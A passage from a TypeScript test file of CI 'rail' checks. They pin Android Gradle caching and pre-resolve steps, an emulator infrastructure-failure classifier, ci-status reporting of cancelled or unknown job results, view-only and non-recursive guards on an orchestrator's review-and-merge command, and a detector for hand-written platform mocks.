      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  e2e:', ci.indexOf('\n  android-e2e:')))
      const runs = job.split('\n').filter((l) => !l.trim().startsWith('#') && l.includes('assert-connected-test-offline.sh'))
      expect(runs, 'the pre-boot check and the retry-prep check').toHaveLength(2)
      const check = job.indexOf('assert-connected-test-offline.sh')
      expect(check).toBeGreaterThan(job.indexOf('resolveConnectedTestDependencies'))
      expect(check).toBeLessThan(job.indexOf('reactivecircus/android-emulator-runner'))
      const prep = job.slice(job.indexOf('Prepare the infrastructure retry'), job.indexOf('infrastructure retry\n', job.indexOf('Prepare the infrastructure retry')))
      expect(prep).toContain('assert-connected-test-offline.sh')
      expect(existsSync(join(process.cwd(), 'scripts', 'ci', 'assert-connected-test-offline.sh'))).toBe(true)
    })

    it('#2971: the main-branch cache warmer primes the connected-test classpaths too, and re-runs on every push to main', () => {
      const warm = readFileSync(join(process.cwd(), '.github', 'workflows', 'android-cache-warm.yml'), 'utf8')
      const runs = warm.split('\n').filter((l) => !l.trim().startsWith('#') && l.includes('gradle-retry.sh'))
      expect(runs.some((l) => l.includes('-I ../../scripts/ci/gradle-resolve-connected-test.init.gradle.kts') && l.includes('resolveConnectedTestDependencies'))).toBe(true)
      const on = (parseYaml(warm) as { on: { push: Record<string, unknown> } }).on
      // No path filter at all, so a change to the init script (or anything else) re-runs it, and
      // every merge restores the entry before the quota's least-recently-used eviction reaches it.
      expect(Object.keys(on.push)).toEqual(['branches'])
    })

    // #3222: two merge groups (#3133, #3192) were ejected by ONE shard's registry miss while its three siblings
    // resolved the same graph. All four had started with an empty Gradle home — the warm entry on main had been
    // evicted by the repository's 10 GB quota — and none of them said so.
    it('#3222: android-e2e annotates a cold Gradle cache right after Setup Gradle, before anything can fail on it', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  ios-build-test:', ci.indexOf('\n  android-e2e:')))
      const setup = job.indexOf('gradle/actions/setup-gradle@')
      const report = job.indexOf('Report whether the Gradle dependency cache was restored')
      expect(report, 'cold-cache report step missing').toBeGreaterThan(setup)
      expect(report).toBeLessThan(job.indexOf('gradle-retry.sh'))
      const step = job.slice(report, job.indexOf('\n      - name:', report + 10))
      expect(step).toContain('::warning title=COLD GRADLE CACHE')
      expect(step, 'a warning, never a failure: a cold cache is slower and riskier, not wrong').not.toMatch(/exit [1-9]/)
    })

    it('#3222: the Gradle cache warmer re-runs often enough to stay the most recently used thing in the quota, and reports the quota', () => {
      const warm = readFileSync(join(process.cwd(), '.github', 'workflows', 'android-cache-warm.yml'), 'utf8')
      const cron = /cron:\s*"([^"]+)"/.exec(warm)?.[1] ?? ''
      // The 11-29 16:46 entry was gone nine hours later; a daily schedule (observed running 9-11h late) cannot hold it.
      expect(cron.split(' ')[1], `schedule "${cron}" must fire at least every 4 hours`).toMatch(/^\*\/[1-4]$/)
      expect(warm).toContain('actions: read')
      expect(warm).toContain('actions/cache/usage')
    })

    it('#3843: the pre-resolve selects AGP 9 Unified Test Platform configurations, not the retired internal prefix', () => {
      const init = readFileSync(join(process.cwd(), 'scripts', 'ci', 'gradle-resolve-connected-test.init.gradle.kts'), 'utf8')
      expect(init).toContain('it.name.startsWith("unified-test-platform") && it.isCanBeResolved')
      expect(init).not.toContain('it.name.startsWith("_internal-unified-test-platform")')
    })

    it('#2969: the pre-emulator resolve (and the retry\'s) also resolves the Unified Test Platform classpaths, and the init script exists', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  e2e:', ci.indexOf('\n  android-e2e:')))
      const resolves = job.split('\n').filter((l) => !l.trim().startsWith('#') && l.includes('gradle-retry.sh') && l.includes('assembleDebugAndroidTest'))
      expect(resolves).toHaveLength(2)
      for (const l of resolves) {
        expect(l).toContain('-I ../../scripts/ci/gradle-resolve-connected-test.init.gradle.kts')
        expect(l).toContain('resolveConnectedTestDependencies')
      }
      const init = readFileSync(join(process.cwd(), 'scripts', 'ci', 'gradle-resolve-connected-test.init.gradle.kts'), 'utf8')
      expect(init).toContain('resolveConnectedTestDependencies')
      expect(init, 'must fail when AGP renames the configurations, not resolve nothing').toContain('check(platform.isNotEmpty())')
    })

    // The job #2853 was first ejected from, on `Could not find junit:junit:4.13.2`. The workflow-wide guard above
    // would also catch a bare ./gradlew here, but it cannot say the steps EXIST: a refactor that moved them into
    // a composite action would leave it green and the job unprotected.
    it('#2870: android-build-test runs its unit tests, lint and APK build through gradle-retry.sh', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const start = ci.indexOf('\n  android-build-test:')
      expect(start, 'android-build-test job missing').toBeGreaterThan(0)
      const job = ci.slice(start, ci.indexOf('\n  android-e2e:', start))
      for (const task of ['testDebugUnitTest', 'lintDebug', 'assembleDebug assembleDebugAndroidTest']) {
        expect(job, `${task} must go through gradle-retry.sh`).toContain(`gradle-retry.sh ${task}`)
      }
    })

    it('#2870: android-e2e resolves and builds through gradle-retry.sh BEFORE the emulator boots, and the retry does too', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  e2e:', ci.indexOf('\n  android-e2e:')))
      const firstEmulator = job.indexOf('reactivecircus/android-emulator-runner')
      const preResolve = job.indexOf('assembleDebug assembleDebugAndroidTest resolveConnectedTestDependencies')
      expect(preResolve, 'pre-resolve step missing').toBeGreaterThan(0)
      // The AVD-snapshot step also uses the emulator action: the pre-resolve must precede ALL of them.
      expect(preResolve).toBeLessThan(firstEmulator)
      const prep = job.slice(job.indexOf('Prepare the infrastructure retry'), job.indexOf('infrastructure retry\n', job.indexOf('Prepare the infrastructure retry')))
      expect(prep).toContain('gradle-retry.sh -I ../../scripts/ci/gradle-resolve-connected-test.init.gradle.kts assembleDebug assembleDebugAndroidTest resolveConnectedTestDependencies')
    })

    // ── #2657: an emulator with no default route reaches the tests as ConnectException, not as an
    // emulator-level line. Evidence is the ROOT CAUSE of every failure, not a log pattern. ──
    const noRoute = {
      marker: true, log: SHARD_LOG, logcat: `${NO_ROUTE}\n`, backend: 'up' as const,
      xml: xmlOf(wrapped(CONNECT), wrapped(CONNECT), wrapped(CONNECT)),
      probe: { auth: probeReport('auth', CONNECT), hubs: probeReport('hubs', CONNECT), logout: PROBE_PASS },
    }

    it('#2657: every scenario AND every failing probe flow rooted in a connect failure to 10.0.2.2, backend live, is infrastructure', () => {
      const v = android(noRoute)
      expect(v).toMatchObject({ kind: 'infra', signatures: 'host-unreachable,no-default-route' })
      // The reason is visible: the cause is named and counted, not just "infra".
      expect(v.detail).toContain('3 failing scenario(s) and 2 failing probe flow(s)')
      expect(v.detail).toContain('Failed to connect to /10.0.2.2:3000')
    })

    it('#2657: the netd route line only NAMES the cause — without it the verdict is the same, without the signature', () => {
      const v = android({ ...noRoute, logcat: 'nothing relevant\n' })
      expect(v).toMatchObject({ kind: 'infra', signatures: 'host-unreachable' })
    })

    it.each([
      ['one scenario fails with an assertion among connect failures', { ...noRoute, xml: xmlOf(wrapped(CONNECT), 'java.lang.AssertionError: expected 1 was 0\nat org.x.Steps.check(Steps.kt:9)') }],
      ['a scenario fails with a connect failure to a DIFFERENT host (the app pointing elsewhere is code, not the harness link)', { ...noRoute, xml: xmlOf(wrapped('java.net.ConnectException: Failed to connect to /192.0.2.7:3000')) }],
      ['a connect failure to the right host that is only QUOTED inside an assertion (root cause is the assertion)', { ...noRoute, xml: xmlOf(`java.lang.AssertionError: wanted a banner, saw "${CONNECT}"\nat org.x.Steps.check(Steps.kt:9)`) }],
      ['a timeout, not a connect failure, even to 10.0.2.2', { ...noRoute, xml: xmlOf(wrapped('java.net.SocketTimeoutException: failed to connect to /10.0.2.2 (port 3000) after 10000ms')) }],
      ['a probe flow fails for another reason while every scenario is a connect failure', { ...noRoute, probe: { auth: probeReport('auth', CONNECT), hubs: probeReport('hubs', 'java.lang.AssertionError: probe saw 500') } }],
      ['the probe gate failed but its reports are not there to attribute', { ...noRoute, probe: undefined }],
      ['the probe gate failed but no report records a failing flow', { ...noRoute, probe: { auth: PROBE_PASS } }],
      ['the host backend is DOWN (the PR may have crashed it, so the emulator is not the one to blame)', { ...noRoute, backend: 'down' as const }],
      ['the host backend was never checked (a mis-wired caller must not buy a retry)', { ...noRoute, backend: null }],
      ['Gradle reports failing tests but the JUnit results record none', { ...noRoute, xml: undefined }],
      ['a JUnit file that cannot be parsed', { ...noRoute, xml: '<testsuites><testcase' }],
      ['the route line in logcat ALONE, with an assertion failure', { marker: true, log: GENUINE_FAILURE, backend: 'up' as const, logcat: `${NO_ROUTE}\n`, xml: xmlOf('java.lang.AssertionError: expected 1 was 0') }],
    ])('#2657 BREAK-IT: %s is NOT infrastructure — no retry', (_n, opts) => {
      const v = android(opts)
      expect(v.kind, v.detail).toBe('genuine')
    })

    it('#2657: a genuine verdict names the root causes it found, so the next unmatched shape is read off the job output', () => {
      const v = android({ ...noRoute, xml: xmlOf(wrapped(CONNECT), 'java.lang.IllegalStateException: no hub selected\nat org.x.Y.z(Y.kt:1)') })
      expect(v.kind).toBe('genuine')
      expect(v.detail).toContain('java.lang.IllegalStateException: no hub selected')
    })

    it('#2657: the workflow hands the classifier the evidence it needs (an unwired call is a silent genuine)', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const call = ci.split('\n').findIndex((l) => l.includes('classify-infra-failure.py android'))
      expect(call, 'the android classify call moved').toBeGreaterThan(0)
      const stmt = ci.split('\n').slice(call - 3, call + 3).join('\n')
      expect(stmt).toContain('--probe-dir "$ANDROID_BUILD_DIR/reports/m1-probe"')
      expect(stmt).toContain('--logcat /tmp/logcat.txt')
      expect(stmt).toContain('--host-backend "$backend"')
      expect(stmt).toContain('http://localhost:3000/api/health/live')
    })
  })
})

/**
 * #2446: ci-status separates "a job said no" from "a job never said anything".
 * Both stay red; only the first is a verdict about the PR.
 */
describe('rail: ci-status reports a job with no verdict as infrastructure, never as a failure and never as green (#2446, #2666)', () => {
  function ciStatus(results: Record<string, string>) {
    const lines = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8').split('\n')
    const job = lines.findIndex((l) => l === '  ci-status:')
    const at = lines.findIndex((l, i) => i > job && l.trim() === '- name: Check all required jobs')
    const run = lines.findIndex((l, i) => i > at && l.trim() === 'run: |')
    const body: string[] = []
    for (const l of lines.slice(run + 1)) {
      if (l.trim() !== '' && !l.startsWith(' '.repeat(10))) break
      body.push(l.slice(10))
    }
    const script = body.join('\n').replace(/\$\{\{ needs\.([\w-]+)\.result \}\}/g, (_m, name: string) => results[name] ?? 'success')
    expect(script, 'ci-status uses an expression this harness does not fill in').not.toContain('${{')
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'ci-status-')))
    try {
      mkdirSync(join(root, 'bin'))
      writeFileSync(join(root, 'bin', 'gh'), `#!/bin/bash\necho "  - android-e2e (2): runner=GitHub Actions 7, cancelled step=Run Cucumber"\n`)
      chmodSync(join(root, 'bin', 'gh'), 0o755)
      const r = spawnSync('bash', ['-e', '-c', script], {
        encoding: 'utf8',
        env: { PATH: `${join(root, 'bin')}:${process.env.PATH ?? ''}`, GITHUB_STEP_SUMMARY: join(root, 'summary'), REPO: 'o/r', RUN_ID: '1', RUN_ATTEMPT: '1', GH_TOKEN: 't' },
      })
      return { status: r.status, out: `${r.stdout}${r.stderr}`, summary: existsSync(join(root, 'summary')) ? readFileSync(join(root, 'summary'), 'utf8') : '' }
    } finally {
      rmSync(root, { recursive: true, force: true })
    }
  }

  it('all green passes; skipped counts as passing', () => {
    expect(ciStatus({ 'ios-e2e': 'skipped' })).toMatchObject({ status: 0 })
  })

  it('a failed job fails ci-status and is NOT called infrastructure', () => {
    const r = ciStatus({ 'android-e2e': 'failure' })
    expect(r.status).toBe(1)
    expect(r.out).toContain('Failed jobs: android-e2e(failure)')
    expect(r.out).not.toContain('INFRASTRUCTURE')
  })

  it('a cancelled job keeps ci-status RED but says it is infrastructure, names the lost shard, and writes the run summary', () => {
    const r = ciStatus({ 'android-e2e': 'cancelled' })
    expect(r.status, 'a job that never reported must not read as passing').toBe(1)
    expect(r.out).toContain('INFRASTRUCTURE (no verdict - not failed)')
    expect(r.out).toContain('android-e2e(cancelled) produced NO VERDICT')
    expect(r.out).toContain('android-e2e (2): runner=GitHub Actions 7')
    expect(r.out).not.toContain('Failed jobs:')
    expect(r.summary).toContain('no verdict, not failed')
  })

  // #2666: `failure` is the ONLY verdict against the PR. Every other result is an
  // absence of one — blaming the PR for it ejects a merge entry over a fault in the
  // environment. The unrecognised value is the point: an allow-list of "known
  // infrastructure results" is what this replaced, and it misfiled `abandoned`.
  it.each(['abandoned', 'timed_out', 'neutral', 'stale', 'some-result-github-adds-next-year', ''])(
    'a job result of %j keeps ci-status RED, is NOT reported as a failure, and says re-queue unchanged',
    (result) => {
      const r = ciStatus({ 'ios-compile-check': result })
      expect(r.status, 'an unrecognised result must never read as passing').toBe(1)
      expect(r.out, 'an unrecognised result must not be scored as a genuine failure').not.toContain('Failed jobs:')
      expect(r.out).toContain('INFRASTRUCTURE (no verdict - not failed)')
      expect(r.out).toContain(`ios-compile-check(${result || 'no result'}) produced NO VERDICT`)
      expect(r.out).toContain('re-queue unchanged')
      expect(r.summary).toContain('no verdict, not failed')
      expect(r.summary).not.toContain('genuine failures')
    },
  )

  it('abandoned AND failed: the failure is still reported as genuine and the abandoned job is not', () => {
    const r = ciStatus({ 'ios-compile-check': 'abandoned', lint: 'failure' })
    expect(r.status).toBe(1)
    expect(r.out).toContain('Failed jobs: lint(failure)')
    expect(r.out).not.toMatch(/Failed jobs:.*ios-compile-check/)
    expect(r.summary).toContain('ios-compile-check(abandoned)')
  })

  it('cancelled AND failed: both are reported, the failure is flagged as genuine, and it is red', () => {
    const r = ciStatus({ 'android-e2e': 'cancelled', lint: 'failure' })
    expect(r.status).toBe(1)
    expect(r.out).toContain('Failed jobs: lint(failure)')
    expect(r.summary).toContain('genuine failures')
  })
})

// ---------------------------------------------------------------------------
// #2742 — `review-and-merge` is view-only by default and bounded.
//
// On 2026-11-11, twice, `review-and-merge` → verification → `review-and-merge`
// reached 44,158 bun processes. These rails pin the SHAPE that keeps the five
// guards in place; the behaviour behind each is exercised in
// review-and-merge.test.ts and review-and-merge-guards.test.ts, and every one
// of these was confirmed to FAIL with its guard removed.
// ---------------------------------------------------------------------------
describe('rail: review-and-merge is view-only by default and cannot recurse (#2742)', () => {
  const src = (name: string): string => readFileSync(join(process.cwd(), 'orchestrator', 'src', name), 'utf8')
  const withoutComments = (text: string): string => text.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '')

  /** Every call of `runReviewAndMerge(` in orchestrator/src, parsed (so a
   *  mention in a comment or string is not a call). */
  function callSites(): { file: string; args: ts.NodeArray<ts.Expression> }[] {
    const out: { file: string; args: ts.NodeArray<ts.Expression> }[] = []
    for (const { file, text } of orchestratorSources()) {
      const sf = ts.createSourceFile(file, text, ts.ScriptTarget.Latest, true)
      const visit = (n: ts.Node): void => {
        if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && n.expression.text === 'runReviewAndMerge') {
          out.push({ file, args: n.arguments })
        }
        ts.forEachChild(n, visit)
      }
      visit(sf)
    }
    return out
  }

  it('has exactly one production call site, and it passes the operator\'s flag — never a literal true', () => {
    const sites = callSites()
    expect(sites.map((s) => s.file.split('/').pop()), 'runReviewAndMerge is called from somewhere other than the CLI').toEqual(['cli.ts'])
    const opts = sites[0]?.args[2]
    expect(opts, 'the call site passes no options object').toBeDefined()
    expect(opts?.getText()).toBe('{ merge: args.merge, fresh: args.fresh }')
  })

  it('no source file spells the opt-in `merge: true` — a call site cannot inherit merge authority', () => {
    const offenders: string[] = []
    for (const { file, text } of orchestratorSources()) {
      const sf = ts.createSourceFile(file, text, ts.ScriptTarget.Latest, true)
      const visit = (n: ts.Node): void => {
        if (ts.isPropertyAssignment(n) && n.name.getText() === 'merge' && n.initializer.kind === ts.SyntaxKind.TrueKeyword) {
          offenders.push(file)
        }
        ts.forEachChild(n, visit)
      }
      visit(sf)
    }
    expect(offenders).toEqual([])
  })

  it('the merge gate is a strict `=== true` on the option, and the merge step sits after it', () => {
    const text = withoutComments(src('review-and-merge.ts'))
    expect(text).toContain('opts.merge === true')
    const gate = text.indexOf('if (!merge) {')
    expect(gate, 'the view-only stop is missing').toBeGreaterThan(-1)
    // Everything that readies or performs a merge comes after the stop.
    for (const afterGate of ['deps.currentHeadSha(pr)', 'deps.requiredChecks(pr)', 'deps.clearForQueue(pr)', 'deps.merge(pr)']) {
      expect(text.indexOf(afterGate), `${afterGate} must come after the view-only stop`).toBeGreaterThan(gate)
    }
  })

  it('the nesting guard is the FIRST thing runReviewAndMerge does, ahead of any gh read or lock', () => {
    const text = withoutComments(src('review-and-merge.ts'))
    const body = text.slice(text.indexOf('export async function runReviewAndMerge('))
    const nested = body.indexOf('deps.nestedIn()')
    expect(nested).toBeGreaterThan(-1)
    for (const later of ['deps.acquireInFlight(', 'deps.prState(', 'processPr(']) {
      expect(body.indexOf(later), `${later} precedes the nesting guard`).toBeGreaterThan(nested)
    }
  })

  it('the in-flight lock is released in a finally, and the attempt ceiling is counted once the head is known', () => {
    const text = withoutComments(src('review-and-merge.ts'))
    expect(text).toMatch(/try \{\s*return await processPr\([^)]*\)\s*\} finally \{\s*claim\.release\(\)\s*\}/)
    expect(text.indexOf('deps.recordAttempt(facts.headSha)')).toBeGreaterThan(text.indexOf('deps.readPr(pr)'))
    expect(text.indexOf('deps.recordAttempt(facts.headSha)')).toBeLessThan(text.indexOf('deps.reviewSet(pr'))
  })

  it('the real wiring uses the real guards, not no-ops', async () => {
    const { defaultReviewAndMergeDeps } = await import('../../orchestrator/src/review-and-merge.js')
    const deps = defaultReviewAndMergeDeps(process.cwd(), () => {})
    vi.stubEnv('FLEET_IN_VERIFICATION', '1')
    try { expect(deps.nestedIn()).toBeDefined() } finally { vi.unstubAllEnvs() }
    vi.stubEnv('FLEET_IN_VERIFICATION', '')
    try { expect(deps.nestedIn()).toBeUndefined() } finally { vi.unstubAllEnvs() }
  })

  // The marker only works if every route into a verification carries it.
  it('every process a verification starts carries the nesting marker', () => {
    expect(withoutComments(src('verify.ts')), 'the test runner does not mark its child').toMatch(/env:\s*withVerificationMarker\((?:env)?\)/)
    expect(withoutComments(src('review.ts')), 'the reviewer engine env does not carry the marker').toContain("env[IN_VERIFICATION_ENV] = '1'")
    const cli = withoutComments(src('cli.ts'))
    for (const cmd of ['verify-ci', 'review-ci', 'review-gate']) {
      expect(cli, `${cmd} is not wrapped as a verification`).toMatch(new RegExp(`'${cmd}':\\s*asVerification\\(`))
    }
  })
})

// #3029. A hand-written `vi.mock('@/lib/platform', () => ({ ...listed exports }))`
// factory is a latent trap: the next export added to platform.ts is silently
// `undefined` in that suite, and the red surfaces as an unrelated assertion
// mismatch far from the cause (#3000 was ejected from the merge queue twice
// that way, and a false "main is broken" alarm followed). A factory must derive
// from the real module — `async importOriginal => ({ ...(await importOriginal()),
// <the stubs> })` — so an added export flows through and a removed one fails
// loudly at import.
const PLATFORM_MODULE = /(^|\/)platform$/
const MOCK_CALLEES = new Set(['mock', 'doMock'])

/** The `vi.mock`/`vi.doMock` calls in `text` that replace a `platform` module
 *  with a factory that does not call its `importOriginal`/`importActual`
 *  parameter — as `file:line` strings. */
function handWrittenPlatformMocks(file: string, text: string): string[] {
  const sf = ts.createSourceFile(file, text, ts.ScriptTarget.Latest, true)
  const bad: string[] = []
  const visit = (node: ts.Node): void => {
    if (
      ts.isCallExpression(node) && ts.isPropertyAccessExpression(node.expression)
      && ts.isIdentifier(node.expression.expression) && node.expression.expression.text === 'vi'
      && MOCK_CALLEES.has(node.expression.name.text)
    ) {
      const [spec, factory] = node.arguments
      if (spec && ts.isStringLiteralLike(spec) && PLATFORM_MODULE.test(spec.text)) {
        const line = sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1
        const hasParam = factory !== undefined && (ts.isArrowFunction(factory) || ts.isFunctionExpression(factory))
          && factory.parameters.length > 0 && ts.isIdentifier(factory.parameters[0].name)
        let derives = false
        if (hasParam) {
          const fn = factory as ts.ArrowFunction | ts.FunctionExpression
          const param = (fn.parameters[0].name as ts.Identifier).text
          const find = (n: ts.Node): void => {
            if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && n.expression.text === param) derives = true
            ts.forEachChild(n, find)
          }
          find(fn.body)
        }
        if (!derives) bad.push(`${file}:${line}`)
      }
    }
    ts.forEachChild(node, visit)
  }
  visit(sf)
  return bad
}

describe('rail: a platform mock derives from the real module (#3029)', () => {
  it('flags a hand-written factory, in every spelling', () => {
    for (const hand of [
      "vi.mock('@/lib/platform', () => ({ a: 1 }))",
      "vi.mock('./platform', () => platform)",
      "vi.doMock('../platform', () => ({ a: 1 }))",
      "vi.mock('./platform', async importOriginal => ({ a: 1 }))",
      "vi.mock('./platform')",
    ]) {
      expect(handWrittenPlatformMocks('x.test.ts', hand), hand).toHaveLength(1)
    }
  })

  it('accepts a factory that spreads the real module', () => {
    for (const derived of [
      "vi.mock('@/lib/platform', async importOriginal => ({ ...(await importOriginal<typeof import('@/lib/platform')>()), a: 1 }))",
      "vi.mock('./platform', async (orig) => ({ ...(await orig<object>()), a: 1 }))",
      "vi.mock('./platform', async function (importActual) { return { ...(await importActual()), a: 1 } })",
      "vi.mock('./not-a-platform-module', () => ({ a: 1 }))",
    ]) {
      expect(handWrittenPlatformMocks('x.test.ts', derived), derived).toEqual([])
    }
  })

  it('no test hand-writes a platform mock factory', () => {
    const tests = trackedFiles().filter((f) => /^(src|tests)\/.*\.test\.tsx?$/.test(f))
    expect(tests.length, 'found no test files to scan').toBeGreaterThan(50)
    const bad = tests.flatMap((f) => handWrittenPlatformMocks(f, readFileSync(f, 'utf8')))
    expect(bad, 'derive these from `importOriginal`, overriding only what the test stubs (#3029)').toEqual([])
  })
})
